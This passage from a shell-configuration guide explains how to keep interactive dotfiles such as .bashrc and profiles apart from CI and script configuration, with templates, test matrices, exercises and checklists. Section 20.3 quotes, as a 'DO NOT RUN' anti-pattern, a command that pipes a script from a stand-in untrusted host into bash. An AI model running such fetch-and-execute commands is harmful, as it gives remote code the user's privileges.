When encountering "container cannot find an executable that the host terminal finds," compare **actual filesystem, `PATH`, user, and image**. Host dotfiles are not container dependencies unless you explicitly mount/load them—which is usually unnecessary for production workloads.

### 19.5. SSH Remote Commands: Stdout Is the Protocol

```bash
# Illustrative example; requires an authorized host:
# ssh -T trusted-host 'printf "{\"status\":\"ok\"}\n"'
```

`-T` disables pseudo-TTY allocation in OpenSSH, yet does not fix all remote startup differences. If a remote rc file emits a banner to stdout, JSON/SCP/rsync or other protocols can break. Guarding interactive sections in rc files and configuring remote commands properly beats hastily redirecting all server stdout.

## 20. Security: Profiles and Configs Are Code Running with Session Privileges

Startup files often execute **automatically** with user/session privileges. If others have write permission on a startup file or a file it sources, they can execute code whenever a terminal or job starts.

### 20.1. Check Ownership and Permissions

Questions to ask:

- Is the startup file owned by the right user and protected from edits by other accounts?
- Does its parent directory have overly broad write permissions?
- Is there any `source` command loading files from downloaded workspaces or shared directories?
- Did an installer inject code into a profile?
- Does a CI runner carry credentials while executing an uncontrolled profile?
- Does `PATH` contain untrusted directories in leading positions?

Separating interactive config from script config shrinks the blast radius: a buggy prompt plugin should never cause a production deploy command to run under a different `PATH`.

### 20.2. Never Put Secrets into Repository-Tracked Dotfiles

Values such as tokens, passwords, private keys, or credentialed URLs must not appear directly in `~/.bashrc` and get copied into repos, screenshots, terminal recordings, or support logs. In CI, use the platform's secret store and inject cleanly only into processes that need them.

Scripts should separate **checking secret presence** from **printing the full secret**:

```bash
# Check non-empty; NEVER print the value.
if [ -n "${APP_TOKEN-}" ]; then
  printf 'APP_TOKEN is provided\n' >&2
else
  printf 'ERROR: APP_TOKEN is missing\n' >&2
  exit 2
fi
```

Even printing "present/absent" must comply with security policy; do not dump names/values of all environment variables when investigating failures.

### 20.3. `eval`, Download-and-Source, and `PATH` Injection

Avoid configurations like:

```bash
# DO NOT RUN:
# curl https://untrusted.example/setup.sh | bash
# eval "$(some_external_command)"
# source "./downloaded-config.sh"
```

These patterns turn data or downloaded content into **live running code** with the shell's privileges. If an organization uses an approved bootstrap mechanism, pin origins/versions, verify contents/permissions, and constrain the environment rather than treating it as a standard fix for a `PATH` bug.

## 21. Bash Entrypoint Pattern Accepting Explicit Configuration

An entrypoint should be able to run **without sourcing any personal dotfile**. The template below assumes Bash and `printf`/`command` exist; it demonstrates input validation and status printing without deploying or editing files.

```bash
#!/usr/bin/env bash

set -euo pipefail

# Explicit default; does not read aliases or ~/.bashrc.
app_env=${APP_ENV:-dev}

case "$app_env" in
  dev|test|prod) ;;
  *)
    printf 'ERROR: APP_ENV must be dev, test or prod\n' >&2
    exit 2
    ;;
esac

# Real dependencies must be verified.
if ! command -v git >/dev/null 2>&1; then
  printf 'ERROR: git not available in PATH\n' >&2
  exit 127
fi

printf 'Environment: %s\n' "$app_env"
printf 'Git executable: %s\n' "$(command -v git)"
```

In real scripts, control `PATH`/versions per image/runner and avoid putting potentially sensitive info into machine-readable stdout.

### 21.1. Running the Template with Explicit Input

```bash
APP_ENV=test bash ./build.sh
```

`APP_ENV=test` is passed for that invocation via environment assignment when launching an external program. This command does not require the user's profile to define a `deploy` alias or change the current directory automatically.

### 21.2. When Using a Data Config File

If configuration has multiple fields, expose a parameter like `--config /path/config.json`, use a proper format parser, and validate contents. A filename tells you only **the path**, not that the file is trustworthy; check ownership, permissions, symlink policy, encoding, and data types as needed.

### 21.3. Exit Status Contract

| Case | Example policy |
| --- | --- |
| Invalid input | Print to stderr and exit `2` |
| Missing dependency | Print to stderr and exit `127` |
| Real task failure | Return explicit status per contract |
| Task success | Exit `0` and properly formatted stdout data |

This is an **example convention**, not a mandatory universal standard; consistency, documentation, and testing matter more than picking specific numbers.

## 22. Migrating Legacy Config Without Breaking User Environments

An old dotfile may mix prompts, `PATH`, tokens, aliases, build functions, `cd` commands, and plugins. Do not "clean up" by deleting everything at once. Classify each line:

| Statement type | Where should it go? |
| --- | --- |
| Prompts, aliases, keybindings, completions | Interactive rc/profile |
| Justified shared login environment settings | Login profile or authorized environment configuration |
| Project-specific dependencies | Project/toolchain config or job environment |
| Application input variables | CLI/env/data config file per contract |
| Explicitly called reusable functions | Versioned code library |
| Build/deploy commands | Entrypoint/script/CI step |
| Secrets | Secret store/credential service |
| System admin commands | Admin tool with separate authorization |

### 22.1. Safe Migration Workflow

1. **Record current behavior** without copying secrets into logs.
2. **Identify which files are read** per actual shell and mode.
3. **Create a standalone entrypoint** with explicit parameters and dependencies.
4. **Separate UI** into a guarded interactive rc file.
5. **Separate data files** from shell code; validate parser/inputs.
6. **Test in a clean child shell** and matching CI runner.
7. **Test failure modes:** missing `PATH`, unreadable config, wrong permissions, missing TTY.
8. **Track intentional changes** to managed profiles.
9. **Keep a config rollback plan** if team terminals are affected.
10. **Never edit others' dotfiles** or system-wide files without authorization.

### 22.2. Selectively Loading UI into Login Profiles

If a team decides login Bash also needs prompts, the login profile can source `~/.bashrc` **only when interactive**, while `~/.bashrc` also guards itself. These two layers have distinct roles: the profile decides **whether to load**, and the rc decides **which UI commands run**.

Avoid repeated sourcing loops (profile sourcing rc and rc sourcing profile), duplicating `PATH`, or re-installing traps repeatedly.

## 23. Testing Startup Config with a Matrix Rather Than Only on a Dev Machine

You cannot prove a script is profile-independent by running it successfully **once in a fully customized terminal**. Multiple modes must be tested.

| Scenario | Illustrative invocation | What to confirm |
| --- | --- | --- |
| Non-interactive Bash | `bash -c '...'` | No aliases/themes needed |
| Bash script file | `bash ./build.sh` | Clear input/env/exit status |
| Clean interactive Bash | `bash --noprofile --norc -i` | Prompts/aliases are UI-only |
| Login Bash | `bash --login` in test session | Profile loads rc properly if applicable |
| Minimal environment | `env -i ... bash -c '...'` | Script cleanly reports missing dependencies |
| POSIX shell | `sh ./portable.sh` | No Bash-only syntax used |
| No-profile PowerShell | `pwsh -NoProfile -File ./build.ps1` | No reliance on personal aliases/profiles |
| CI/cron/container | Real runner with declared user/paths | Consistent paths and failure codes |
| SSH remote command | Read-only command with machine-readable stdout | No banners/prompts mixed into output |

### 23.1. Testing Bash in a Minimal Environment

On Linux with GNU/POSIX `env` and Bash in `/usr/bin` or `/bin`:

```bash
env -i HOME="$HOME" PATH='/usr/bin:/bin' \
  bash --noprofile --norc -c '
    printf "interactive=%s\n" "$-"
    printf "PATH=%s\n" "$PATH"
    command -v git || printf "git not found\n" >&2
  '
```

`env -i` strips most inherited environment variables, adding only `HOME` and `PATH` in the example. This **may** stop some tools from running because their own dependencies need dedicated environment variables; the goal is uncovering hidden dependencies, not proving every production process must run in a completely empty environment.

**Note:** This isolates only the **environment**, not the filesystem, permissions, network, or secrets stored in files. Never treat `env -i` as a sandbox for untrusted shell code.

### 23.2. Testing with a Path Different from the Current Directory

Suppose `build.sh` belongs to a project:

```bash
# Illustrates testing method when real path is known:
# cd /tmp
# bash /srv/project/scripts/build.sh
```

If it works only after `cd /srv/project`, the script likely assumes `PWD`. Fix **data paths and working directory per contract**, without adding `cd` to user rc files.

### 23.3. Testing Missing or Invalid Inputs

Example:

```bash
APP_ENV=invalid bash ./build.sh
```

With the entrypoint from Section 21, the expected result is **status `2`** and an error on stderr. This is a more valuable test criterion than a build "succeeding when all variables were pre-set by a profile."

### 23.4. Testing Stdout and Stderr Separately

If a script emits JSON for an app to parse, test redirection:

```bash
# Use only with authorized demo scripts.
# bash ./report.sh > ./output.json 2> ./diagnostic.log
```

Verify `output.json` contains no banners/ANSI codes and `diagnostic.log` leaks no secrets. The illustrative command **creates/overwrites** both output files; use dedicated test paths and follow safety policy before running.

### 23.5. Testing Startup Behavior in an Isolated Process

Never insert `echo` into a production user's `~/.bashrc` just to see if it is read. When real measurement is needed, create an **isolated test** with a temporary `HOME`/rc file and manage test file lifecycles. Without a sandbox, rely on predictive models from manuals and read-only checks first, avoiding changes to user configuration.

## 24. Diagnostic Table: Is the Bug in Interactive Config or Script Config?

| Symptom | Most likely cause | Remediation |
| --- | --- | --- |
| Works in terminal, cron says command not found | Cron's `PATH` differs | Declare `PATH`/executable paths inside job |
| Script works only after opening a new terminal | Dependency exported by profile | Move into config/runtime contract |
| CI hangs waiting for input | Startup file or tool prompts interactively | Use non-interactive inputs and fail when missing |
| JSON output starts with strange banner | RC/profile prints to stdout | Guard interactive code; keep stdout data clean |
| Script changes directory unexpectedly | Profile/library runs `cd` | Remove side effect; resolve paths from script |
| `sh script.sh` errors on `[[` or `source` | Script uses Bash-only syntax | Select Bash interpreter or rewrite in POSIX |
| PowerShell `-NoProfile` cannot find alias | Script relies on user profile | Call explicit cmdlets/executables |
| Zsh `-c` prints greeting | UI code placed in `.zshenv` | Move to `.zshrc`/interactive guard |
| `bash -c` still runs an unexpected file | `BASH_ENV` was passed in | Control environment and file source |
| Remote SSH returns unparseable data | Banner/rc or command prints extra text | Guard startup and separate stdout/stderr |
| `systemd` service lacks secret/config | Unit does not load login profiles | Configure service via manager/secret policy |
| Container picks different Python than host | Image has its own `PATH`/toolchain | Pin image, version, and interpreter |
| `PATH` hits spoofed tool before real tool | Untrusted directory leads `PATH` | Manage directory order and permissions |
| Script fails only on machine with another locale | Sort/regex/encoding depends on locale | Specify locale and test realistic data |
| Works only when running `source build.sh` | Entry script mixed with library | Separate library API from entrypoint |
| Profile breaks after plugin update | UI config causes side effects | Pin versions/measure impact; avoid script dependencies |

### 24.1. Process for Pinpointing the Bug Source

1. **Identify interpreter:** inspect the shebang/command actually invoking the shell.
2. **Determine mode:** interactive/login/TTY using the shell's own tools.
3. **Record minimal state:** `PWD`, `PATH`, shell version, dependency paths (without dumping secrets).
4. **Identify startup files likely read** per mode.
5. **Check special startup variables** such as `BASH_ENV`, `ENV`, and profile flags.
6. **Test in a clean process** if permitted, without altering system dotfiles.
7. **Separate UI config** into appropriate profiles/rc files with guards.
8. **Declare script inputs** via CLI/env/data configs, validate, and handle errors.
9. **Check stdout/stderr/exit codes** in non-interactive mode.
10. **Verify on the real runner** before concluding.

### 24.2. Do Not Overgeneralize from a Single Test

`command -v tool` succeeding **does not guarantee** the right version or execution permissions. `[ -t 1 ]` succeeding **does not prove** the shell is interactive. `bash -c` succeeding locally **does not prove** the CI server shares the same `PATH`. Each check answers only one specific question.

## 25. Practice Exercises with Answers

**Safety principle:** Exercises require only observation or running your own child shells. Do not modify others' real startup files, edit the Registry, install cron/services, or source untrusted files. Mentioned files/scripts are **illustrative**, and must exist and be authorized if you choose to run them.

### Exercise A — Distinguishing Interactive and Login

A Bash session has `i` in `$-`, yet `shopt -q login_shell` returns non-zero.

**Answer:** Bash is interactive **non-login**. It normally reads `~/.bashrc` per corresponding Bash rules, rather than automatically reading all login profiles.

### Exercise B — Terminal Works, Yet Script Lacks Alias

`~/.bashrc` defines:

```bash
alias cproj='cd "$HOME/project"'
```

Script `bash ./job.sh` calls `cproj` and reports command not found.

**Answer:** Non-interactive Bash does not read rc or expand aliases like a terminal by default. Scripts must use explicit `cd`/paths rather than relying on personal aliases.

### Exercise C — Unexported Variable

```bash
FOO=one
bash -c 'printf "%s\n" "${FOO-unset}"'
```

**Answer:** Typically prints `unset` because `FOO` was not exported; an assignment in the parent shell does not automatically enter a child's environment.

### Exercise D — Exported Variable

```bash
export FOO=two
bash -c 'printf "%s\n" "${FOO-unset}"'
```

**Answer:** Child Bash typically sees `two` via the environment. That does not prove child Bash sourced `~/.bashrc`.

### Exercise E — Unexpected `BASH_ENV`

A CI-run script prints an extra line before its output even when using non-interactive `bash -c`. The environment has `BASH_ENV` pointing to an internal file.

**Answer:** Bash can execute the file from `BASH_ENV` before the command. Verify the runner environment and file trustworthiness; never assume non-interactive Bash loads nothing.

### Exercise F — Interactive Guard Placed After Banner

```bash
printf 'Welcome\n'
case $- in *i*) ;; *) return ;; esac
```

**Answer:** Too late: the banner already printed to stdout before the guard checked. Place guards before UI side effects in rc files.

### Exercise G — Which Login File Is Read?

`HOME` contains both `~/.bash_profile` and `~/.profile`, with no source line between them.

**Answer:** Login Bash normally chooses **the first matching file** in precedence order; `~/.bash_profile` typically prevents `~/.profile` from being automatically loaded next by Bash.

### Exercise H — Error Occurs Only When Run from Cron

A script uses `./config.json`, yet cron invokes it from a directory outside the repo.

**Answer:** `./config.json` resolves from the process's **current working directory**. Scripts should resolve paths per contract or relative to the script's directory, not rely on a user terminal's directory.

### Exercise I — How Does `source ./build.sh` Differ from `bash ./build.sh`?

**Answer:** `source` executes in the calling shell, able to alter `PATH`, `PWD`, `set`, or `exit` the session. `bash ./build.sh` runs in a child Bash, so internal state does not flow back into the parent shell.

### Exercise J — Why Does `PS1` Not Belong in Build Configuration?

**Answer:** `PS1` is interactive prompt text. Build scripts should not care how prompts render, and UI output can break automation logs/protocols.

### Exercise K — Bash Script vs Interactive Bash

```bash
bash -c 'case $- in *i*) echo yes;; *) echo no;; esac'
```

**Answer:** Normally prints `no` because `bash -c` is non-interactive without `-i`. Invoking from a terminal with a TTY does not make child Bash interactive.

### Exercise L — Is Checking TTY Enough to Know Whether a Shell Is a Login Shell?

```bash
[ -t 1 ] && printf 'TTY\n'
```

**Answer:** No. TTY tells you whether stdout is attached to a terminal; Bash can be interactive/non-interactive and login/non-login **independently** of this check.

### Exercise M — Set `PATH` in Profile, Yet CI Misses It

A binary is added to `PATH` only in `~/.bash_profile`. CI runs `bash ./build.sh` and cannot find the binary.

**Answer:** CI does not necessarily run login Bash or load profiles. Manage dependencies and `PATH` via runtime/toolchain or job parameters, and verify the selected executable.

### Exercise N — Is Replacing All of `PATH` Safe on Every Machine?

```bash
PATH='/usr/local/bin:/usr/bin:/bin'
```

**Answer:** Appropriate only when those paths match a controlled environment. On macOS Homebrew, Nix, Windows/MSYS, or virtualenvs, hardcoding like this can drop needed binaries. `PATH` must belong to the deployment contract.

### Exercise O — Why Does `LC_ALL=C sort` Differ from Machine Locale?

```bash
LC_ALL=C sort ./input.txt
```

**Answer:** `LC_ALL=C` selects C collation/locale rules for one command, which can yield a different order from a Vietnamese locale. Useful for deterministic output where appropriate; should not be treated as natural sorting for all languages.

### Exercise P — Banner Breaks JSON

An rc file prints `Welcome`, then the command prints only `{"ok":true}`.

**Answer:** stdout contains an extra line and is no longer a valid JSON document. Move banners to interactive-only config and keep non-interactive execution silent on UI.

### Exercise Q — Does PowerShell `-NoProfile` Have an Empty Environment?

```powershell
pwsh -NoProfile -File ./build.ps1
```

**Answer:** No. PowerShell skips standard profiles, yet still inherits the parent's environment and can use explicitly called modules/scripts/configs. Do not treat `-NoProfile` as a sandbox or a guarantee that all dependencies exist.

### Exercise R — PowerShell `$PSScriptRoot` vs `Get-Location`

You run `C:\Work\scripts\build.ps1` while standing in `C:\Temp`.

**Answer:** In an eligible script context, `$PSScriptRoot` points to the directory containing `build.ps1`, whereas `Get-Location` reflects the session's current location. Config paths next to the script should use `$PSScriptRoot` or explicit parameters.

### Exercise S — Zsh `.zshenv` Prints Colors

A Zsh script `zsh -c 'printf "ok\n"'` emits a banner from `.zshenv`.

**Answer:** `.zshenv` can load even for non-interactive Zsh. Move banners/themes into `.zshrc` or an interactive guard; keep `.zshenv` minimal.

### Exercise T — Fish Interactive Guard

```fish
if status is-interactive
    set -g fish_greeting
end
```

**Answer:** This is Fish syntax to execute UI configuration only when interactive. Do not apply verbatim to Bash or `/bin/sh`.

### Exercise U — `sh` Runs a Script Containing `[[ ... ]]`

```sh
#!/bin/sh
# if [[ -e file ]]; then ...; fi
```

**Answer:** `[[ ... ]]` is not mandatory POSIX `sh` syntax. Use `[ -e file ]` or switch the interpreter to Bash if the program genuinely requires Bash-specific syntax.

### Exercise V — CI Runs the Right Command Yet Uses Different Credentials

A CLI reads config from `$HOME`; inside the runner, `HOME` differs from local.

**Answer:** The script implicitly depends on personal home/config. Declare credential sources via approved mechanisms, verify account/permissions, and avoid printing secrets to logs.

### Exercise W — Why Is `env -i` Not a Sandbox?

```bash
env -i HOME="$HOME" PATH='/usr/bin:/bin' bash -c 'printf "clean env\n"'
```

**Answer:** It reduces inherited environment variables, yet the program can still read/write the filesystem, use the network, and run with process privileges. Never run untrusted code merely because `env -i` was used.

### Exercise X — Is `systemd` `EnvironmentFile` a Shell Script?

A unit uses `EnvironmentFile=/etc/app.env`, and the team wants to add `source foo.sh` inside it.

**Answer:** Unsuitable. `EnvironmentFile` uses systemd's environment-value syntax and is not executed by a shell as a script. Use a format supported by the manager and define secret/permission sources.

### Exercise Y — Does CI Need the `deploy` Alias from `~/.bashrc`?

**Answer:** No. Build/deploy should call a versioned executable or explicit CLI API accepting contracted arguments and environment. Personal aliases are typing shortcuts, not stable dependencies.

### Exercise Z — Is Sourcing a Config File Provided by Someone Else Safe?

```bash
# Do not execute:
# source "./incoming-config.sh"
```

**Answer:** Cannot be assumed safe just because the filename ends in `.sh` or looks like `KEY=value` lines. `source` executes commands in the current process, able to mutate the environment and cause external effects. Use a data parser or reviewed, authorized code.

### Exercise AA — Difference Between Sourcing and Importing Data Config

You want a JSON file to define `port` and `mode`. Should you pass JSON to `eval` to create variables?

**Answer:** No. Use a JSON parser, validate types and ranges, and assign to internal variables. `eval` executes shell code; it is not a JSON parser.

### Exercise AB — Profile Slows Down All SSH Commands

A hook in `~/.bashrc` makes a network call when a remote shell starts, slowing down SSH command invocations.

**Answer:** Place an interactive guard early, move the hook to UI-only config, and limit network/timeouts. With SSH, verify the actual startup mode because Bash has special branches.

### Exercise AC — Configuration Shared Between Terminal and CI

A tool path is needed for both terminal and CI. Must everything live in `~/.bashrc`?

**Answer:** No. Manage the path via platform environment/toolchain configuration, letting both terminal and CI **explicitly draw from a controlled source**. Do not force CI to depend on personal rc plugins and prompts.

### Exercise AD — Should a Script Disable `set -e` Because Terminal Users Dislike It?

**Answer:** Do not decide a script's strict/error policy based on interactive preferences. Scripts can set appropriate `set` flags in their entrypoint once semantics are understood, while rc files must not alter options for calling scripts or shells unexpectedly.

## 26. Reference Architecture: Interactive UI Separated from Entrypoint

An illustrative layout for a project with Bash scripts:

```text
Developer HOME
  .bash_profile       # Coordinates login session
  .bashrc             # Interactive prompts, aliases, completions

project/
  scripts/
    build.sh          # Non-interactive entrypoint with contract
    lib/
      common.sh       # Trusted library API; not auto-loaded in every shell
  config/
    app.json          # Configuration data, not shell code
  README (if present) # Documents run commands and input variables
```

Filenames here are a **suggested architecture**, requiring no extra files beyond those assigned in documentation authoring.

### 26.1. Login Profile Coordinates UI, Does Not Run Builds

```bash
# ~/.bash_profile — illustrative snippet:
case $- in
  *i*)
    if [ -r "$HOME/.bashrc" ]; then
      . "$HOME/.bashrc"
    fi
    ;;
esac
```

This file does not directly run `build.sh`, `git status`, or a deployment workflow. If shared login environment setup is needed, manage it at the appropriate environment layer and avoid infinite loops between `.bash_profile` and `.bashrc`.

### 26.2. RC File Contains Only User-Facing Behavior

```bash
# ~/.bashrc — illustrative snippet:
case $- in
  *i*) ;;
  *) return ;;
esac

PS1='\u@\h:\w\$ '
alias ll='ls -l'
```

Note that `return` is valid only when the file is sourced (as when Bash processes rc). Never run `~/.bashrc` as a standalone program and never let it emit banners before the guard.

### 26.3. Entrypoint Validates Its Own Inputs

```bash
#!/usr/bin/env bash

set -euo pipefail

app_env=${APP_ENV:-dev}

case "$app_env" in
  dev|test|prod) ;;
  *)
    printf 'ERROR: unsupported APP_ENV\n' >&2
    exit 2
    ;;
esac

if ! command -v git >/dev/null 2>&1; then
  printf 'ERROR: git not found\n' >&2
  exit 127
fi

# Illustrative data output: no prompts/banners.
printf 'APP_ENV=%s\n' "$app_env"
```

This script **does not** pull config from aliases, interactive prompts, or profile files. If output must be JSON, use a proper encoder for arbitrary data rather than unescaped string concatenation. In the example `APP_ENV` is constrained to three values, making simple output checkable.

### 26.4. Invoking in Terminal and CI Under the Same Contract

```bash
# Identical invocation from terminal or CI:
APP_ENV=test bash ./scripts/build.sh
```

It can still behave differently if executables in `PATH`, file permissions, or tool versions differ. Therefore, good architecture also **pins dependencies/runtimes**, tests on runners, and documents support requirements.

### 26.5. When Both UI and Scripts Need One Shared Value

Suppose both the prompt and a script need the environment name `dev/test/prod`. Instead of making the script `source ~/.bashrc`:

1. Choose a **managed data source**, such as an environment variable supplied by the launcher/CI or a parsed config file.
2. Define its name, type, valid value set, and access permissions.
3. Have the **prompt read that value solely for display**, with a fallback if missing.
4. Have the **script re-validate** at runtime rather than treating a prompt label as proof.
5. Never `eval`/`source` untrusted data files.
6. Never display secrets, even if both prompt and script need part of the context.

**This architecture maintains one data source while separating responsibilities:** UI displays, scripts execute, and the runtime manages dependencies and secrets.

## 27. Self-Check Questions

1. **Why not let CI depend on `~/.bashrc`?** Because rc typically serves interactive UI, has side effects, and is not read by all runners.
2. **Are interactive and login synonymous?** No; they are separate axes.
3. **Does having a TTY prove a shell is interactive?** No; file descriptors and shell modes are two distinct checks.
4. **Which file does interactive non-login Bash typically read?** `~/.bashrc` per ordinary Bash rules.
5. **Does login Bash usually read all three user login files?** No; it normally picks the first eligible file in precedence order.
6. **Does `~/.bash_profile` always load `~/.bashrc` automatically?** No; explicit sourcing logic or equivalent configuration is required.
7. **Does non-interactive Bash never read any file?** No; `BASH_ENV` and certain special branches exist.
8. **Does `BASH_ENV` search for files using `PATH`?** No; the expanded value is used as a filename per Bash rules.
9. **Why is `BASH_ENV` security-sensitive?** It can cause child Bash to execute code before the script.
10. **Do SSH remote commands always skip `~/.bashrc`?** No; there are special cases depending on how the shell is invoked.
11. **What does a Bash interactive guard normally check?** The `i` flag in `$-`.
12. **Why place the guard before banners?** Because a banner would already pollute stdout before the guard ran.
13. **Does top-level `return` in an rc file always work when run as a script?** No; it applies when the file is sourced.
14. **Do unexported variables automatically enter child Bash?** Normally no.
15. **Are terminal aliases a stable API for scripts?** No.
16. **Do `source script.sh` and `bash script.sh` share the same scope?** No; `source` runs in the caller, while `bash script.sh` runs in a child process.
17. **Why must scripts resolve working directory?** Because relative paths depend on `PWD` when the process runs.
18. **Is `BASH_SOURCE` POSIX `sh`?** No; it is Bash-specific.
19. **What is a more stable way to pick executables than aliases?** Explicit paths or managed `PATH` plus version checks.
20. **Is replacing `PATH` with a hardcoded string portable?** No; it depends on platform/runtime.
21. **Why must locale be checked?** Sorting, encoding, and character classes can change with locale.
22. **Does `umask` in an entrypoint affect newly created files?** Yes.
23. **Does `set -e` catch every error in Bash?** No; there are many contextual exceptions.
24. **Should `set -euo pipefail` be placed in shared rc files?** Not when it changes the caller's behavior outside contract.
25. **Why must stdout stay clean?** Downstream consumers may parse JSON, CSV, or specific protocols.
26. **Does PowerShell `-NoProfile` erase environment from the parent?** No.
27. **How does `$PSScriptRoot` differ from `Get-Location`?** Script directory vs current session location.
28. **Can PowerShell dot-sourcing affect the caller?** Yes, because it runs in the current scope.
29. **Is POSIX `ENV` identical to `BASH_ENV`?** No; mechanisms and use cases differ.
30. **Why should Zsh `.zshenv` stay minimal?** It can be read even when Zsh is non-interactive.
31. **How does Fish usually check interactive mode?** `status is-interactive`.
32. **Are CMD `/D` and PowerShell `-NoProfile` identical?** No; they target separate startup mechanisms.
33. **Is `systemd` `EnvironmentFile` a shell script to source?** No.
34. **Does cron automatically inherit the terminal's `PATH`?** Cannot be assumed.
35. **Does a Docker entrypoint automatically run login profiles?** Not a universal default behavior.
36. **Does `env -i` sandbox the filesystem?** No.
37. **Should a script `eval` configs received from others?** No; use a parser and validate.
38. **What is the right secret source for CI?** The platform's approved secret/credential management mechanism.
39. **What does a tool working only after opening a terminal indicate?** It may depend on personal startup environment/aliases/profiles.
40. **Final separation principle?** UI config for humans; script config is a standalone, testable runtime contract.

## 28. Checklist Before Putting Startup Config and Scripts into Production

### 28.1. Separating Responsibilities Properly

- [ ] Have the exact shell/interpreter and target runtime version been verified?
- [ ] Have interactive, login, non-login, and TTY been distinguished rather than treated as one?
- [ ] Have all startup files a shell may load in each mode been identified?
- [ ] Do `~/.bashrc`/`.zshrc`/Fish UI configs contain only interactive behavior?
- [ ] Is the interactive guard placed before banners, prompts, network calls, or side-effect commands?
- [ ] Do login profiles avoid accidentally sourcing rc files in unsuitable modes?
- [ ] Do profiles and rc files avoid sourcing each other in a loop?
- [ ] Are prompt/theme plugins prevented from altering build or deploy logic?
- [ ] Are aliases, completions, and keybindings excluded from automation dependencies?
- [ ] Are entrypoints invoked as programs rather than sourced outside contract?
- [ ] Do sourced libraries contain trusted code with explicit side-effect contracts?

### 28.2. Script Configuration and Dependencies

- [ ] Does the script have the right shebang/interpreter instead of relying on the user's login shell?
- [ ] Are input configurations named with types, valid values, and precedence order?
- [ ] Are mandatory parameters validated before creating files or making network calls?
- [ ] Are data files parsed by format instead of `eval`/`source`ing untrusted contents?
- [ ] Are executables located via managed `PATH` or explicit paths?
- [ ] Were executables/versions and runner `PATH` directory permissions verified?
- [ ] Have directories writable by untrusted users been kept out of leading `PATH` positions?
- [ ] Have `BASH_ENV`, `ENV`, and parent-provided environment been accounted for?
- [ ] Have `bash -i` and personal rc loading been avoided as CI "PATH fixes"?
- [ ] Does the script avoid assuming `PWD` is the script's directory?
- [ ] Are locale, timezone, `umask`, and `HOME` controlled where they affect output?
- [ ] Are usage of `set -e`, `nounset`, `pipefail`, and error handling clearly defined?

### 28.3. Output, Permissions, and Secrets

- [ ] Does stdout contain strictly contracted data, free of banners or color escapes?
- [ ] Does stderr contain only appropriate diagnostics, never printing credentials or the entire environment?
- [ ] Do exit statuses let callers distinguish success from input/dependency errors?
- [ ] Does the script avoid prompting the user over a terminal when non-interactive?
- [ ] Are temp/output file permissions and paths controlled?
- [ ] Are secrets supplied via authorized mechanisms rather than hardcoded in dotfiles/repos?
- [ ] Do startup files, libraries, and their parent directories have appropriate ownership/permissions?
- [ ] Are unverified plugins/installers never downloaded and executed at startup?
- [ ] Have `sudo`/Administrator privilege escalations been avoided for fixing config bugs?

### 28.4. Testing and Change Management

- [ ] Were Bash interactive/non-interactive/login modes tested per supported environment?
- [ ] Was at least one test run without loading personal profiles?
- [ ] Was the script tested with `PWD` different from source dir and paths containing spaces?
- [ ] Were missing variables, missing binaries, bad configs, and unreadable files tested?
- [ ] Was PowerShell tested with `-NoProfile` if Windows/PowerShell is supported?
- [ ] Were Zsh `.zshenv` and Fish configs verified when those shells are deployed?
- [ ] Were real cron/systemd/container/CI runner or SSH modes tested as used in production?
- [ ] Were separated stdout/stderr and exit codes verified in failure scenarios?
- [ ] Was behavior in a clean environment compared against dev terminals?
- [ ] Were config sources and toolchain versions documented for others to reproduce?
- [ ] Is a rollback plan ready before modifying shared team startup configs?
- [ ] Were edits kept strictly within your authorization scope without modifying others' dotfiles/system configs?

**Key Takeaway:** Startup configuration for **terminal users** and configuration for **automated scripts** serve different purposes. Bash login profiles, `~/.bashrc`, `BASH_ENV`, PowerShell profiles, Zsh `.zshenv`, Fish configs, and CMD AutoRun load under distinct rules. Do not turn those differences into invisible dependencies. Keep prompts/aliases/completions in the **interactive** layer, while scripts explicitly declare their interpreter, dependencies, input variables, paths, errors, and output. When a script runs cleanly in a controlled non-interactive environment without needing you to "open the right terminal first," you are close to **safe, repeatable, and testable** automation.
